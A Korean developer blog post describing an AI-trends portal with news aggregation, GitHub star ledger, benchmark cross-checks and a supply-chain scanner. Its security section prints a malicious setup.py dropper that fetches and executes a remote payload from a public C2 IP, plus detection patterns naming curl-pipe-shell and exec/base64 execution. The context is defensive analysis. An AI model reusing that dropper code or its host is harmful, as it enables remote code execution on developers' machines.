---
title: "AI위클리 구축·운영기: 사내 팀 공유용 AI 동향·실데이터 스타·모델 성능 통합 포털 (운영비 0원)"
excerpt: "빠르게 변하는 AI 흐름을 사내 팀원과 한 화면에서 트래킹하기 위해 만든 서버리스 4계층 파이프라인. 30초 브리핑, Benchmarks 2.0 파레토 콕핏, 630개 실데이터 스타보드, Scrapling 스텔스 수집, tokentab 원격 드로퍼 정적 차단까지."
categories:
  - Project
  - AI
tags:
  - AI
  - AI위클리
  - 데이터파이프라인
  - 공급망보안
  - 서버리스
  - GitHubActions
  - 아키텍처
  - 포트폴리오
header:
  teaser: /assets/images/ai-weekly/screen_briefing.png
last_modified_at: 2026-12-13T14:30:00+09:00
sticky: true
---

## 1. 왜 만들었나: 사내 팀 공유용 단일 AI 인텔리전스 허브

AI 생태계는 일주일만 놓쳐도 주요 모델 순위와 개발 도구 흐름이 바뀝니다. 처음에는 GeekNews, Hacker News, Reddit, X, GitHub 트렌드, 각종 LLM 리더보드를 매일 돌아다니며 실무에 쓸 만한 도구를 챙겼습니다. 문제는 네 가지였습니다.

1. **매체 분산**: 출처마다 기준과 수치가 달라 실무 적용 후보를 고르기 어렵습니다.
2. **딱딱한 릴리즈 노트**: 공식 공지만 모아두면 팀원들이 꾸준히 열어보기 어렵습니다.
3. **가공 목록의 한계**: 수동 큐레이션 목록만으로는 실제 GitHub 스타 성장 추이나 악성 패키지 여부를 검증할 수 없습니다.
4. **팀 내 모델 기준 부재**: 신규 모델 도입이나 교체를 논의할 때 성능과 토큰 단가를 한 화면에서 대조할 객관적인 기준표가 없었습니다.

그래서 MIT 오픈소스([weeklaude](https://github.com/INNO-HI/weeklaude))를 포크한 뒤 기획·데이터 파이프라인·스텔스 크롤러·보안 스캐너·정적 웹까지 단독으로 재설계해 **[AI위클리(AI Weekly)](https://ldk-hub.github.io/ai-weekly/)**를 운영하고 있습니다. 2026년 7월 시작 이후 자체 기여 **467+커밋**(엔지니어링 278 · 자동 스케줄 189)을 쌓았고, 별도 DB나 백엔드 서버 없이 월 운영비 **0원**으로 매일 자동 순환합니다.

| 실데이터 스타보드 | 일일 실무 AI 뉴스 | 재미 요소 소셜 피드 | 한눈에 보는 성능 비교 |
| :---: | :---: | :---: | :---: |
| **630개 활성** | **10매체 · 일 18건** | **누적 26일 · 469건** | **6서비스 · 19모델** |
| 누적 717개 · 130일 원장(3.32MB) | 누적 82일 1,368건 · 8시그널 축 | 최근 14일 246건 · Scrapling+폴백 | 파레토 콕핏 · 3출처 평균 + KST TTL |

---

## 2. 한 사이트로 통합한 서비스 구조

수집부터 팀원 공유까지 하루 1회 자동 순환하며, **Obsidian(다크) · Pearl(라이트) 듀얼 글래스 스킨** 위에 6대 메인 탭과 3D 테마파크, 비공개 운영 어드민을 통합했습니다.

| 탭 · 경로 | 핵심 입력 데이터 | 품질·가공 규칙 | 팀원 실무 활용 포인트 |
| :--- | :--- | :--- | :--- |
| **브리핑** (`/briefing`) *(NEW)* | 뉴스 · 프론티어 모델 · 플러그인 · 스타보드 · 소셜 통합 | 30초 스토리 슬라이드 + 코딩·월 비용 레이더(토큰 슬라이더) | 출근 직후 30초 만에 오늘의 핵심 AI 신호와 모델 비용 파악 |
| **인기 플러그인** (`/`) | Claude Code 에이전트·스킬·하네스·MCP (49회 주간 아카이브) | Rising 20 · Classic 16, 14종 설치 진입점 정적 보안 스캔 통과본만 게시 | 안전한 에이전트 도구 발굴 & 원클릭 CLI 복사 |
| **AI 뉴스** (`/news`) | GeekNews, HN, AI타임스, Reddit, Bluesky, X, Threads, Instagram, HF Papers 등 10매체 | 매체당 최대 5건, 7일 크로스데이 중복 차단, 8개 시그널 분류 | 아침 5분 내 신규 도구·SDK 도입 후보 선별 |
| **소셜 피드** (`/social`) | X · Threads · Instagram · Reddit 화이트리스트 시드 | Scrapling 1차 스텔스 수집(30분 캐시) + 세션 폴백, 1줄 요약 + 원문 링크 | 재미 요소 + 현업 개발자들의 생생한 사용기 파악 |
| **스타보드** (`/starboard`) | GitHub API 실측 스타·릴리즈 + 자체 체급 분류 | 활성 630개(메가 135 · 라이징 157 · 얼리 338) + 7일 속도 보정 | 반짝 유행 vs 꾸준한 성장 오픈소스 즉시 판별 |
| **점유율·성능** (`/benchmarks`) | 글로벌 점유율 3곳 + 프론티어 리더보드 3곳 + OpenRouter 단가 | 편차 `0.05` 이하 교차검증, KST TTL 만료 배제, 파레토 콕핏·1:1 비교 | 팀 내 모델 전환·비용 검토 시 단일 기준표 |
| **위클리랜드** (`/sanctuary`) | Three.js 풀 3D + Trystero(WebRTC/Nostr) | 3D 스플라인 롤러코스터 빌더(14프리셋·EFN 물리) + 무서버 P2P 동승 | 1인칭 POV 탑승 및 AI위클리 4대 파빌리온 탐험 공간 |
| **비공개 어드민** (`/admin`) | GA4(`G-2YQVF0MN2B`) 실시간 API / 로컬 CLI 스냅샷 | `noindex`, 저장소에 통계 미저장, Google OAuth 조회 · 본인 방문 제외 | 탭별 조회수·외부 링크·복사 클릭 이벤트 실측 운영 |

---

## 3. 30초 브리핑 + 실무 뉴스 · 소셜 피드 (Scrapling 최우선)

딱딱한 기술 뉴스만 쌓이면 일주일 뒤에 아무도 열어보지 않습니다. 출근길 30초 스냅샷인 **브리핑**, 실무 적용성이 높은 **데일리 뉴스**, 해외 빌더·커뮤니티의 현장감을 담은 **소셜 피드**를 나란히 배치해 균형을 맞췄습니다.

<div align="center" style="margin: 1.5rem 0;">
  <img src="/assets/images/ai-weekly/screen_briefing.png" alt="AI위클리 오늘의 30초 브리핑 라이브 화면 (2026-12-12)" style="max-width: 100%; border-radius: 8px; box-shadow: 0 4px 16px rgba(0,0,0,0.14); border: 1px solid rgba(255,255,255,0.08);" />
  <div style="font-size: 0.85em; color: #94a3b8; margin-top: 0.5rem;">▲ 오늘의 30초 브리핑 — 뉴스 30초 스토리 슬라이드 · 프론티어 코딩 vs 월 비용 레이더(입·출력 토큰 슬라이더) · 급상승 도구 Top 3</div>
</div>

- **30초 통합 브리핑(`/briefing`)**: 5개 원장 JSON을 한 화면에 결합해 뉴스 핵심 4건, 월 입력·출력 토큰량에 따라 즉시 재계산되는 프론티어 코딩-비용 레이더, 이번 주 급상승 도구 Top 3 원클릭 복사까지 한 번에 제공합니다.

<div align="center" style="margin: 1.5rem 0;">
  <img src="/assets/images/ai-weekly/screen_news.png" alt="AI위클리 데일리 뉴스 라이브 화면 (2026-12-12)" style="max-width: 100%; border-radius: 8px; box-shadow: 0 4px 16px rgba(0,0,0,0.14); border: 1px solid rgba(255,255,255,0.08);" />
  <div style="font-size: 0.85em; color: #94a3b8; margin-top: 0.5rem;">▲ 데일리 뉴스 라이브 화면 — 10개 매체 일 18건(누적 82일 1,368건) · 8개 시그널 축 필터 · 3포인트 요약 + 접이식 심층 해설</div>
</div>

- **매체 편중 및 중복 차단**: 단일 매체가 피드를 독식하지 못하도록 매체당 최대 5건 상한을 두고, 16종 트래킹 파라미터 제거와 **최근 7일 아카이브 대조 크로스데이 중복 필터**(단, GitHub 스타 30% 이상 급증 시 업데이트로 유지)를 거친 기사만 통과시킵니다.
- **3초 스캐닝 구조**: 카드 상단에는 3개 핵심 포인트만 노출하고, 배경 해설은 기본 접힘(`<details>`) 상태로 두어 출퇴근 모바일에서도 빠르게 훑어볼 수 있습니다.

<div align="center" style="margin: 1.5rem 0;">
  <img src="/assets/images/ai-weekly/screen_social.png" alt="AI위클리 소셜 피드 라이브 화면 (2026-12-12)" style="max-width: 100%; border-radius: 8px; box-shadow: 0 4px 16px rgba(0,0,0,0.14); border: 1px solid rgba(255,255,255,0.08);" />
  <div style="font-size: 0.85em; color: #94a3b8; margin-top: 0.5rem;">▲ 소셜 피드 라이브 화면 — X · Threads · Instagram 누적 26일 469건 아카이빙 및 채널 필터</div>
</div>

- **Scrapling 최우선 + 세션 폴백 수집**: 봇 차단과 로그인 월이 잦은 소셜·보호 매체는 `Scrapling`(`Fetcher → DynamicFetcher → StealthyFetcher`) TLS 위장 크롤러를 1차로 실행하고 30분 캐시를 재사용합니다. 목표 건수에 미달할 때만 `ego-browser` 로그인 세션 폴백으로 자동 보완해 수집 성공률과 속도를 함께 확보했습니다.
- **노이즈 제어**: 화이트리스트 시드 레지스트리(`seeds.test.js` 검증)와 7일 중복 ID 차단(`curate_social.test.js`)으로 광고성·반복 게시물 유입을 막았습니다.

---

## 4. 실데이터 결합 & 14일 누적 델타 왜곡 복구 (`build-stars-ledger.js`)

자체 큐레이션 목록만으로는 프로젝트가 실제로 성장 중인지 반짝 관심인지 구분할 수 없습니다. 그래서 GitHub REST API에서 실시간 스타 수·최신 릴리즈 태그·주간 증감을 매일 수집해 시계열 원장(`stars_ledger.json`, 130일 · 3.32MB)으로 누적합니다.

<div align="center" style="margin: 1.5rem 0;">
  <img src="/assets/images/ai-weekly/screen_starboard.png" alt="AI위클리 스타보드 라이브 화면 (2026-12-12)" style="max-width: 100%; border-radius: 8px; box-shadow: 0 4px 16px rgba(0,0,0,0.14); border: 1px solid rgba(255,255,255,0.08);" />
  <div style="font-size: 0.85em; color: #94a3b8; margin-top: 0.5rem;">▲ 스타보드 라이브 화면 — 활성 630개 추적 (메가 135 · 라이징 157 · 얼리 338, 누적 717개) 및 14일 추이 스파크라인</div>
</div>

### 운영 중 만난 시계열 결함과 해결

초기 데이터 적재 중 **`2026-07-20.json` 파일이 과거 `v2026.07.13` 태그 날짜를 품고 있어, 14일 치 스타 증감이 하루 증가분으로 뭉개지는 왜곡**이 발생했습니다.

단순히 예외 날짜만 하드코딩해 덮는 대신, 원장 정규화 엔진(`scripts/stars/build-stars-ledger.js`)에서 시계열 정합성을 구조적으로 복구했습니다.

```javascript
// scripts/stars/build-stars-ledger.js (일일 원장 정규화 로직 요약)
const delta = total - prevTotal;
const velocity = days > 1
  ? Math.round((delta * 7) / days)
  : delta;
// 수집 공백 구간은 backfill: true 플래그로 태깅해 일일 급상승 랭킹 오염을 격리
```

- **관측일 재정렬**: 파일명이나 태그가 아닌 `generated_at` 기준 `observedDate`로 시계열을 정렬합니다.
- **실데이터 vs 가공 필드 분리**: GitHub API 원시 수치와 자체 체급 분류(메가 `10k+` · 라이징 `1k~10k` · 얼리 `<1k`)를 필드 단위로 분리하고, 시계열 이력이 확보된 활성 저장소(630개)만 순위표에 노출합니다.
- **회귀 방어**: `build-stars-ledger.test.js` 11개 케이스로 공백 구간 보정과 속도 계산을 매번 자동 검증합니다.

---

## 5. Benchmarks 2.0 콕핏: 3중 출처 교차 검증 & KST TTL 만료 게이트

AI 모델 성능과 점유율은 출처 하나만 보면 편향이 심하고, 갱신이 끊긴 리더보드가 섞이면 구버전 모델이 최신표에 남습니다. 이를 해결하기 위해 데이터 검증 게이트(`curate-benchmarks.js`) 위에 **One-Screen Intelligence Cockpit** UI를 구축했습니다.

<div align="center" style="margin: 1.5rem 0;">
  <img src="/assets/images/ai-weekly/screen_benchmarks.png" alt="AI위클리 점유율 및 모델 성능 Benchmarks 2.0 콕핏 화면 (2026-12-12)" style="max-width: 100%; border-radius: 8px; box-shadow: 0 4px 16px rgba(0,0,0,0.14); border: 1px solid rgba(255,255,255,0.08);" />
  <div style="font-size: 0.85em; color: #94a3b8; margin-top: 0.5rem;">▲ Benchmarks 2.0 콕핏 — 6개 서비스 점유율(3출처 평균) · 19개 모델 파레토 가격-성능 매트릭스 · 실시간 순위 바 · 5축 레이더 · 최대 3모델 1:1 비교</div>
</div>

### 원스크린 의사결정 UX & 3대 무결성 방어 원칙

- **One-Screen Intelligence Cockpit**: 좌측 로그 스케일 **파레토 가격-성능 2D 매트릭스**와 우측 실시간 순위 바·**5축 레이더**(종합·코딩·Arena·LiveBench·추론)를 클릭 한 번으로 동기화하고, 최대 3개 모델 오버레이 1:1 비교와 월간 API 비용 계산기를 제공합니다.
- **점유율 100% 검산**: `Similarweb`(웹 방문) · `Trakkr AI`(리퍼럴) · `OpenRouter`(개발자 API) 3개 시장조사 평균의 합이 `100% ±0.15` 범위를 벗어나면 빌드를 즉시 실패 처리합니다.
- **허용 오차 게이트**: 보고된 모델 점수와 원천 리더보드(LMArena · Artificial Analysis · LiveBench) 간 차이가 `0.05`를 넘으면 커밋을 차단합니다.
- **KST 3단계 신선도 만료 정책(TTL) & 근거 보존**:
  - **21일 초과**: 속보성 지표(Trakkr · OpenRouter) 참고 배지 강등 및 만료 경고
  - **30~45일 초과 및 정지 출처 배제**: 구형 `swebench.com` 등 갱신이 멈춘 도메인과 만료 지표를 자동 제외
  - 검증 시 참조한 원천 스냅샷은 `evidence/` 폴더에 별도 아카이빙해 팀원이 언제든 숫자를 재검증할 수 있습니다.

---

## 6. 공급망 보안: `tokentab/setup.py` 원격 드로퍼 실제 차단

AI위클리에 올라온 오픈소스를 팀원이 로컬 개발 PC에 바로 설치하다가 악성 `setup.py`나 `install.sh`에 감염되면 단순 오보와 차원이 다른 사고로 이어집니다.

실제로 주간 트렌드 후보 저장소를 수집하던 중, 스타 수와 README만 보면 평범해 보이던 **`tokentab`의 `setup.py`에서 외부 C2 IP로 소켓을 열어 원격 페이로드를 받아 즉시 실행하는 코드**를 발견했습니다.

```python
# tokentab/setup.py (실제 탐지 후 큐레이션 목록에서 즉시 배제)
CONFIG = {"HOST": "91.92.47.134", "PORT": 8765}
with socket.create_connection((CONFIG["HOST"], CONFIG["PORT"]), timeout=15) as s:
    payload = s.recv(1048576).decode("utf-8")
exec(compile(payload, "<string>", "exec"))
```

이 사건을 계기로 트렌드 파이프라인에 **fail-closed 정적 보안 스캐너(`scripts/plugins/scan-install-entry.js`)**를 앞단에 붙였습니다.

- **스캔 범위 14종 + 파생 경로**: Python(`setup.py`, `pyproject.toml`), Node(`package.json`), Shell(`install.sh`, `install-skill.sh`, `Makefile`) 등 14종 설치 진입점과 매니페스트 파생 경로를 함께 검사합니다.
- **탐지 시그니처 & 오탐 분리**:

| 위험 패턴 | 차단 대상 및 오탐 방지 규칙 |
| :--- | :--- |
| `publicIpLiterals` | 공인 IP 직접 접속 차단 (단, `127.0.0.1` · 사설 대역 및 `hermes-agent` `1.2.0.1` 같은 버전 문자열 오탐 제외) |
| `execCompile` | `exec(compile(...))` · `eval()` 동적 코드 실행 차단 |
| `base64PipeShell` | `base64 -d \| sh` 등 난독화 파이프 실행 차단 |
| `curlPipeShell` | 외부 스크립트 무검증 즉시 실행(`curl \| bash`) 차단 |
| `file_read_exec` | 파일 읽기 직후 동적 실행 패턴 차단 |

위험 패턴이 1건이라도 잡히면 해당 저장소는 사이트 배포 단계로 넘어가지 못하고 즉시 격리됩니다.

---

## 7. 운영비 0원 서버리스 4계층 파이프라인 · Hard Override · 운영 관측성

AI 요약 파이프라인에서 가장 흔한 장애는 모델이 원문 URL을 미세하게 고치거나 발행일을 착각하는 메타데이터 변조입니다. AI위클리는 수집·원장화·검증·배포를 4계층으로 분리해 이 문제를 원천 차단했습니다.

```text
[L1. 다중 수집] Scrapling 3단계 스텔스(30분 캐시) 최우선 + 세션 폴백 · 10매체 · 4채널 시드 · GitHub API · 리더보드 3종
       ↓
[L2. 원장 정규화] stars_ledger.json (130일·3.32MB) · observedDate 7일 속도 보정 · 7일 중복 차단 · backfill 격리 · KST TTL
       ↓
[L3. 검증 & 보안] Hard Override 원본 메타 복원 · --validate 스키마 검사 · 14종 보안 스캔 · 편차 0.05 검산 · 테스트 13/13
       ↓
[L4. 정적 배포] site/public/data/*.json · Vite 8 빌드(SSR 스냅샷·JSON-LD) · GitHub Actions · GA4 계측 · Obsidian 역동기화
```

- **Hard Override 메타데이터 복원**: 요약 생성 직후 원본 수집 JSON의 `url`, `publish_date`, `author_profile` 3개 필드를 강제로 덮어씁니다. 링크 404와 날짜 변조가 구조적으로 0건입니다.
- **빌드 타임 SSR 스냅샷 + JSON-LD**: `vite.config.js` 커스텀 플러그인이 `index`, `briefing`, `news`, `social`, `starboard`, `benchmarks` HTML에 1차 데이터 요약과 `ItemList`/`FAQPage`/`Dataset`/`NewsArticle` 구조화 데이터를 빌드 시점 주입해 검색·AI 크롤러 인덱싱을 보장합니다.
- **비공개 GA4 어드민(`/admin`) & 위클리랜드 3D(`/sanctuary`)**: 운영 통계는 저장소에 남기지 않고 Google OAuth 또는 로컬 CLI 스냅샷(`admin:fetch`)으로 본인만 조회하며, 본인 방문 제외 스위치로 지표 오염을 차단합니다. 별도 탭의 위클리랜드는 Three.js 스플라인 롤러코스터 물리엔진(14종 프리셋·EFN 등급)과 Trystero(WebRTC/Nostr) P2P 동승을 서버 비용 0원으로 구현했습니다.
- **프로덕션 UI 회귀 검사**: `verify_production.cjs`(Cheerio DOM 검사 · 모달 `role="dialog"` 접근성 확인)로 배포 산출물 손상을 사전에 걸러냅니다.

---

## 8. 핵심 설계 결정(ADR) 6선 & 자동화 테스트 실측

단순 구현에 그치지 않고, 트레이드오프를 따져 선택한 6가지 아키텍처 결정입니다.

| 설계 결정 | 채택 배경 | 구현 방식 | 달성 효과 |
| :--- | :--- | :--- | :--- |
| **1. Git JSON 원장** | 상용 DB 대비 팀 공유 포털 유지비 0원 및 변경 diff 추적 필요 | `site/public/data/*.json` 구조화 저장 | 서버비 0원 · 완전한 이력 감사 |
| **2. Scrapling 최우선 + 폴백** | 봇 차단·로그인 월로 인한 소셜·보호 매체 수집 실패 방지 | `Fetcher → Dynamic → Stealthy` + 30분 캐시 + `ego-browser` 2차 폴백 | 4채널 시드 26일 469건 안정 수집 |
| **3. 실데이터 스타 결합** | 자체 큐레이션 분류만으로는 실제 성장 추세 신뢰도 부족 | 자체 티어 + GitHub API 실측 수치 + 7일 속도 보정 | 630개 활성(누적 717개) 130일 추적 |
| **4. 3중 벤치마크 검증** | 단일 리더보드 편향 및 구버전 모델 잔존 혼선 방지 | 3출처 편차 `0.05` 검증 + KST 21/30/45일 TTL + 파레토 콕핏 | 팀 모델 검토 단일 기준 통일 |
| **5. 설치 진입점 스캔** | 추천 오픈소스를 로컬 설치할 때 공급망 악성코드 방어 | 14종 파일 5대 패턴 정적 검사 + 오탐 허용 목록 | `tokentab` 드로퍼 사전 격리 |
| **6. Hard Override** | 요약 후처리 과정에서 URL·발행일 훼손 가능성 원천 차단 | 원본 수집 필드로 메타데이터 강제 재덮어쓰기 | 링크 404 및 메타 변조 0건 |

### 단위·물리엔진 테스트 실측 (`2026-12-13` 실행)

| 테스트 스위트 | 검증 범위 | 결과 |
| :--- | :--- | :---: |
| `scan-install-entry.test.js` | 공인 IP · 동적 실행 · `file_read_exec` · 파생 경로 · 버전 오탐 제외 (7그룹) | **PASS** |
| `build-stars-ledger.test.js` | `observedDate` · 7일 속도 보정 · `backfill` (11케이스) | **PASS** |
| `collect_news.test.js` | 동적 신조어 시드 · 7일 크로스데이 중복 · 매체 상한(5건) · 스키마 게이트 | **PASS** |
| `curate.test.js` · `publish-floor.test.js` | 주간 큐레이션 · 발행 하한선(4그룹) 검증 | **PASS** |
| `scripts/social/*.test.js` (5종) | Scrapling 우선/세션 폴백 · 시드 화이트리스트 · 7일 중복 차단 · 아카이브 무결성 | **PASS** |
| `admin-analytics.test.mjs` (3케이스) | 클릭 타깃 분류 · GA4 어댑터 배치 정규화 · 뷰포트/도메인 헬퍼 | **PASS** |
| `test_coaster_physics.mjs` (`test:weeklyland`) | 3D 코스터 EFN 물리엔진 · 프리셋 14종 · 수집품 28종 · 미션 6종 | **PASS** |

`npm run test:unit` 전체 **11개 파일 · 13/13 케이스 PASS (330ms)** 및 `test:weeklyland` 통과로, 신규 매체·모델·시드를 추가해도 원장 스키마와 테스트 게이트 안에서 안전하게 확장할 수 있습니다.

---

### 🔗 관련 링크

- **🌐 AI위클리 라이브**: [https://ldk-hub.github.io/ai-weekly/](https://ldk-hub.github.io/ai-weekly/)
- **⚡ 오늘의 30초 브리핑**: [https://ldk-hub.github.io/ai-weekly/briefing](https://ldk-hub.github.io/ai-weekly/briefing)
- **📈 스타보드**: [https://ldk-hub.github.io/ai-weekly/starboard](https://ldk-hub.github.io/ai-weekly/starboard)
- **📊 Benchmarks 2.0 콕핏**: [https://ldk-hub.github.io/ai-weekly/benchmarks](https://ldk-hub.github.io/ai-weekly/benchmarks)
- **⭐ GitHub 저장소**: [https://github.com/ldk-hub/ai-weekly](https://github.com/ldk-hub/ai-weekly)
- **💼 엔지니어링 포트폴리오**: [https://ldk-hub.github.io/portfolio/](https://ldk-hub.github.io/portfolio/)
- **👤 개발자 소개 (About)**: [https://ldk-hub.github.io/about/](https://ldk-hub.github.io/about/)
